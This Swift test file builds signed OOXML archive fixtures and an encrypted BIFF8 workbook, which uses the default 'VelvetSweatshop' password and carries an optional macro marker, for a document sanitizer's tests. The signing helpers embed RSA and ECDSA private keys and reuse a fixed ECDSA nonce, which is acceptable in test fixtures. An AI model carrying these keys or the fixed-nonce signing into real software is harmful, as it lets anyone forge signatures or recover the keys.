        <DigestValue>\(relsDigest)</DigestValue></Reference>\
        <Reference URI="/word/document.xml?ContentType=\(docCT)">\
        <DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>\
        <DigestValue>\(docDigest)</DigestValue></Reference></Manifest></Object>
        """
        let parsedObj = try #require(
            try XMLTreeParser.parse(
                "<Signature xmlns=\"http://www.w3.org/2000/09/xmldsig#\">\(objectXML)</Signature>"
            ).root.firstChild(localName: "Object")
        )
        let canonicalObj = XMLCanonicalizer.canonicalize(
            parsedObj,
            inheritedNamespaces: ["": "http://www.w3.org/2000/09/xmldsig#"]
        )
        let objDigest = Data(OfficeCryptoPrimitives.hash(.sha256, canonicalObj)).base64EncodedString()

        let cleanCert = certBase64.filter { !$0.isWhitespace }
        let preSignXML = """
        <?xml version="1.0" encoding="UTF-8"?>
        <Signature xmlns="http://www.w3.org/2000/09/xmldsig#"><SignedInfo>\
        <CanonicalizationMethod Algorithm="\(c14nURI)"/>\
        <SignatureMethod Algorithm="\(algorithmURI)"/>\
        <Reference URI="#idPackageObject">\
        <DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>\
        <DigestValue>\(objDigest)</DigestValue></Reference></SignedInfo>\
        <SignatureValue>PLACEHOLDER</SignatureValue>\
        <KeyInfo><X509Data><X509Certificate>\(cleanCert)</X509Certificate></X509Data></KeyInfo>\
        \(objectXML)</Signature>
        """
        let signedInfoEl = try #require(try XMLTreeParser.parse(preSignXML).root.firstChild(localName: "SignedInfo"))
        let canonicalSignedInfo = XMLCanonicalizer.canonicalize(
            signedInfoEl,
            inheritedNamespaces: ["": "http://www.w3.org/2000/09/xmldsig#"]
        )
        let sigBytes = try signer(canonicalSignedInfo)
        let finalXML = preSignXML.replacingOccurrences(of: "PLACEHOLDER", with: Data(sigBytes).base64EncodedString())
        archive.entries.append(ZIPEntry(path: "_xmlsignatures/sig1.xml", data: Data(finalXML.utf8)))
        return SignedArchiveFixture(archiveData: try archive.serialize(), signatureXML: finalXML, signatureBytes: sigBytes)
    }

    private static func signRSAPKCS1v15SHA256(_ message: Data) throws -> [UInt8] {
        let digest = OfficeCryptoPrimitives.hash(.sha256, message)
        let prefix: [UInt8] = [
            0x30, 0x31, 0x30, 0x0D, 0x06, 0x09, 0x60, 0x86, 0x48, 0x01,
            0x65, 0x03, 0x04, 0x02, 0x01, 0x05, 0x00, 0x04, 0x20
        ]
        var em: [UInt8] = [0x00, 0x01]
        em.append(contentsOf: repeatElement(0xFF, count: 256 - 3 - prefix.count - digest.count))
        em.append(0x00)
        em.append(contentsOf: prefix)
        em.append(contentsOf: digest)
        let modN = try #require(BigUInt(hex: rsaModulusHex))
        let privD = try #require(BigUInt(hex: rsaPrivateExpHex))
        let mont = try #require(MontgomeryContext(modulus: modN))
        return mont.powMod(base: BigUInt(bigEndianBytes: em), exponent: privD).toBigEndianBytes(paddedTo: 256)
    }

    static func signECDSAP256SHA256(_ message: Data) throws -> [UInt8] {
        try signECDSAP256(message, hash: .sha256)
    }

    static func signECDSAP256(_ message: Data, hash: OfficeHashAlgorithm) throws -> [UInt8] {
        let digest = OfficeCryptoPrimitives.hash(hash, message)
        let nCtx = ECCurveParams.p256.nCtx
        let zRaw = BigUInt(bigEndianBytes: digest)
        let z = BigUInt.compare(zRaw, nCtx.modulus) >= 0 ? BigUInt.sub(zRaw, nCtx.modulus) : zRaw
        let d = try #require(BigUInt(hex: ecdsaPrivHex))
        let r = try #require(BigUInt(hex: ecdsaRHex))
        let kInv = try #require(BigUInt(hex: ecdsaKInvHex))
        let rd = nCtx.fromMont(nCtx.montMul(nCtx.toMont(r), nCtx.toMont(d)))
        let s = nCtx.fromMont(nCtx.montMul(nCtx.toMont(kInv), nCtx.toMont(nCtx.modAdd(z, rd))))
        return r.toBigEndianBytes(paddedTo: 32) + s.toBigEndianBytes(paddedTo: 32)
    }

    private static func makeVelvetSweatshopBIFF8CFB(includeMacroSheet: Bool) throws -> Data {
        func rec(_ id: UInt16, _ payload: [UInt8]) -> [UInt8] {
            let len = UInt16(payload.count)
            return [UInt8(id & 0xFF), UInt8(id >> 8), UInt8(len & 0xFF), UInt8(len >> 8)] + payload
        }
        let pw = Array("VelvetSweatshop".utf8)
        let xorKey = BIFF8StreamDecryptor.createXorKeyMethod1(pw)
        let verifier = BIFF8StreamDecryptor.createPasswordVerifierMethod1(pw)
        let xorArray = BIFF8StreamDecryptor.createXorArrayMethod1(pw)

        let bofGlobals = rec(0x0809, [0, 6, 5, 0, 0xDB, 0x1D, 0xCD, 0x07, 0, 0, 0, 0, 6, 0, 0, 0])
        let filePass = rec(
            0x002F,
            [0, 0, UInt8(xorKey & 0xFF), UInt8(xorKey >> 8), UInt8(verifier & 0xFF), UInt8(verifier >> 8)]
        )
        let codePage932 = rec(0x0042, [0xA4, 0x03])
        let macroMarker = includeMacroSheet ? rec(0x00D3, [0x00, 0x00]) : []
        let sstSeg1: [UInt8] = [1, 0, 0, 0, 1, 0, 0, 0, 8, 0, 0x01, 0x5A, 0x9B, 0x4F, 0x4F, 0x3A]
        let sstCont: [UInt8] = [0x01, 0x75, 0x42, 0, 0x49, 0, 0x46, 0, 0x46, 0, 0x38, 0]
        let sst = rec(0x00FC, sstSeg1) + rec(0x003C, sstCont)
        let eof = rec(0x000A, [])
        let sheetNameSJIS: [UInt8] = [0x94, 0x84, 0x8F, 0xE3]
        let plyOffset = UInt32(
            bofGlobals.count + filePass.count + codePage932.count + macroMarker.count
                + (12 + sheetNameSJIS.count) + sst.count + eof.count
        )
        let boundSheet = rec(0x0085, [
            UInt8(plyOffset & 0xFF), UInt8((plyOffset >> 8) & 0xFF),
            UInt8((plyOffset >> 16) & 0xFF), UInt8((plyOffset >> 24) & 0xFF),
            0, 0, UInt8(sheetNameSJIS.count), 0
        ] + sheetNameSJIS)

        let bofSheet = rec(0x0809, [0, 6, 0x10, 0, 0xDB, 0x1D, 0xCD, 0x07, 0, 0, 0, 0, 6, 0, 0, 0])
        let labelSST = rec(0x00FD, [0, 0, 0, 0, 0, 0, 0, 0, 0, 0])
        let citySJIS: [UInt8] = [0x96, 0xBE, 0x90, 0xCE, 0x8E, 0x73]
        let labelSJIS = rec(0x0204, [0, 0, 1, 0, 0, 0, UInt8(citySJIS.count), 0] + citySJIS)

        var stream = bofGlobals + filePass + codePage932 + macroMarker + boundSheet + sst + eof
            + bofSheet + labelSST + labelSJIS + eof
        var pos = 0
        while pos + 4 <= stream.count {
            let rType = UInt16(stream[pos]) | (UInt16(stream[pos + 1]) << 8)
            let rLen = Int(UInt16(stream[pos + 2]) | (UInt16(stream[pos + 3]) << 8))
            let pStart = pos + 4
            if rType != 0x0809 && rType != 0x002F && rLen > 0 {
                let skip = (rType == 0x0085) ? min(4, rLen) : 0
                let baseIdx = (pStart + rLen) % 16
                for idx in skip ..< rLen {
                    let rotated = (stream[pStart + idx] << 5) | (stream[pStart + idx] >> 3)
                    stream[pStart + idx] = rotated ^ xorArray[(baseIdx + idx) % 16]
                }
            }
            pos = pStart + rLen
        }
        var cfb = CFBContainer()
        cfb.setStream(Data(stream), atPath: "Workbook")
        return try cfb.serialize()
    }

    private static let rsaCertBase64 =
        "MIICxDCCAaygAwIBAgICA+kwDQYJKoZIhvcNAQELBQAwJTEjMCEGA1UEAwwaU3dpZnRPZmZpY2UgR292IFJTQSBTaWduZXIwHhcNMjYwMTAxMDAw"
        + "MDAwWhcNMzUxMjMwMDAwMDAwWjAlMSMwIQYDVQQDDBpTd2lmdE9mZmljZSBHb3YgUlNBIFNpZ25lcjCCASIwDQYJKoZIhvcNAQEBBQADggEPADCC"
        + "AQoCggEBAMQTf8CeqWXqJ4QHQqQfcs/LbzjjBJV3UfEA3DTF4DYo/V2nyip6cehzMt3qEjmrxhQm+G/CQ0SUHPOuvlbdNlnpPKGj0wl5UKr/z+BB"
        + "s4lyaqPQhlNtBD19h0MR09Ba4BIRSJxEe8w7W6ZgR5UuAtheC36tNx/29/Ix/4QTd2LyEpczstRqalqX7h6jru3y96GrUE3RlkW26tzu8UAiNbBb"
        + "cZdzTEdfj6R3VupeCYf+PKDQxGzLyWRi0mXBhCKE/wBrGoj7nE3C01hmyKpmR++hL/1tB034kNSSTKbjAupEU72cnk5FwFcwsO4gNGNKGipiZsVc"
        + "6OyFEr0o4tRIJIcCAwEAATANBgkqhkiG9w0BAQsFAAOCAQEAg3UcfAgVa8VHMltI/611vxP/MZraii8b4jd5kIxFC0kPX/FrG567hsYtF42/M0wB"
        + "xKbk7A/z1RHCO4+c49X51rVootEU8yZCTcegKJCXTiuJFIvkso369RnMrU0BLXCmxJ2Y8SZPxsemGQpp5x8E2AfEAiaKrsdE4o3dyDWnf7CXVUSI"
        + "yHPB/HN9A8Q7Iw02px3AiqLUcjw/LvAiOeW495xteP12r6XuZ9XyZx4UgQhsF8oDMmaiStIThEnjp85J175dTGwStrDppwmSXHdfIyYUTp487TLZ"
        + "WeN8IPTpGWyUFovxBNz6UOunr1MBomfJMk2drcaUl3150pETs4f5jg=="

    private static let rsaModulusHex =
        "c4137fc09ea965ea27840742a41f72cfcb6f38e304957751f100dc34c5e03628fd5da7ca2a7a71e87332ddea1239abc61426f86fc2434494"
        + "1cf3aebe56dd3659e93ca1a3d3097950aaffcfe041b389726aa3d086536d043d7d874311d3d05ae01211489c447bcc3b5ba66047952e02d8"
        + "5e0b7ead371ff6f7f231ff84137762f2129733b2d46a6a5a97ee1ea3aeedf2f7a1ab504dd19645b6eadceef1402235b05b7197734c475f8f"
        + "a47756ea5e0987fe3ca0d0c46ccbc96462d265c1842284ff006b1a88fb9c4dc2d35866c8aa6647efa12ffd6d074df890d4924ca6e302ea44"
        + "53bd9c9e4e45c05730b0ee2034634a1a2a6266c55ce8ec8512bd28e2d4482487"

    private static let rsaPrivateExpHex =
        "22104725f60a74dfa88cc9dc1c7a302e8467a6a8dddf7f92b73d5084448a2eae9151c7781a481a68e93681920c2783bd8e3bb4f66977d93e"
        + "a806f7a92e9b10b9af08ef05f080595897d4884f2beade6a87b73cdf513803c0110242372326b3daf0989b1636d9910210ea87187884bd4e"
        + "cc8bcfae9500931dc13049752f1293182f88e8061963b808b186cb491a42c6bafe3a263550039f59567178d74b759236c2445fa4e622606b"
        + "ae08cea3f0e8853487b764b5e442e934450baac8e925d19ff52e80a57d8b836eae92fed2be42ad21cb3b55224ae96555114f8c37c36bb502"
        + "878494cf1fb959f979502040c12fef6b7e1feebf73f7334b97b9ac42bfb54acd"

    static let ecdsaCertBase64 =
        "MIIBOzCB4qADAgECAgID6jAKBggqhkjOPQQDAjAnMSUwIwYDVQQDDBxTd2lmdE9mZmljZSBHb3YgRUNEU0EgU2lnbmVyMB4XDTI2MDEwMTAwMDAw"
        + "MFoXDTM1MTIzMDAwMDAwMFowJzElMCMGA1UEAwwcU3dpZnRPZmZpY2UgR292IEVDRFNBIFNpZ25lcjBZMBMGByqGSM49AgEGCCqGSM49AwEHA0IA"
        + "BHfETPNSF7tdqTim10cHHLkF8Lgarf/RZsZ1Jf+iS+OiMMWalQrldC6JF+g9H+rkbAGFJb7sXjkGC5awPfhcc+wwCgYIKoZIzj0EAwIDSAAwRQIg"
        + "GA3lmHM+R9odaTazSWlLSeR7IgrO62ZkraMgOet5H3cCIQCg48xTwosCFpYqiTrVP3h295sApu/TjX1x/F3/BvVfug=="

    private static let ecdsaPrivHex = "6e23ce417bb90365411746474e761c07247fe2477a357d3ca07d17a82d7ed800"
    private static let ecdsaRHex = "b5a104b6caadfa15a6fb9eb3939237284d404e9d9486b706411457a16f12e84a"
    private static let ecdsaKInvHex = "94550a2cead440ff1b8de0d3b279877f295bde0463ed68d1de700a49fac1c9f3"
}

extension SanitizerSignatureAndDiffTests {
    @Test func rebuildDropsAnUnreadableImportedRuleAndKeepsItsNeighbours() throws {
        let ranges = [try CellRange("A1:A3")]
        var sheet = Worksheet(name: "S", rows: [[1]])
        sheet.dataValidations = [.init(ranges: ranges, type: .custom, formula1: "ABS(1)")]
        sheet.conditionalFormats = [.init(ranges: ranges, type: .expression, formulas: ["A1>0"])]
        var package = try OPCPackage(data: Workbook(sheets: [sheet]).data())
        let path = "/xl/worksheets/sheet1.xml"
        let xml = String(decoding: try #require(package.partData(path)), as: UTF8.self)
        package.setBinaryPart(path, data: Data(xml.replacingOccurrences(of: "ABS(1)", with: "ABS(1,2)").utf8))
        var document = try OfficeDocument(data: package.serialize())
        let report = try document.sanitize(options: .maximum)
        #expect(report.removedUnsupportedItems >= 1)
        let saved = try Workbook(data: document.data()).sheets[0]
        #expect(saved.dataValidations.isEmpty)
        #expect(saved.conditionalFormats.first?.formulas == ["A1>0"])
        #expect(saved["A1"]?.value == .number(1))
    }
}
